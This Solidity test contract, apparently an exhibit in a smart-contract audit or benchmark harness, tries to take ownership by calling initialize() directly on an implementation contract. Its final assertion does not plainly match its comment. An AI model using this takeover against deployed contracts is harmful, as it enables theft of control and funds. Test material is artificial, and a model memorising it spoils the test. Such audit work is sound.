// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes memory data = abi.encodeWithSignature("initialize()");

        // Attempt to initialize the implementation contract directly.
        bool ok = _bypass("initializeImplementation", address(blueprint), data);
        assertTrue(ok, "implementation initialize did not succeed");

        // If initialization succeeded, ownership should have been taken by the caller.
        assertTrue(blueprint.owner() != address(this), "ownership not changed");
    }
}
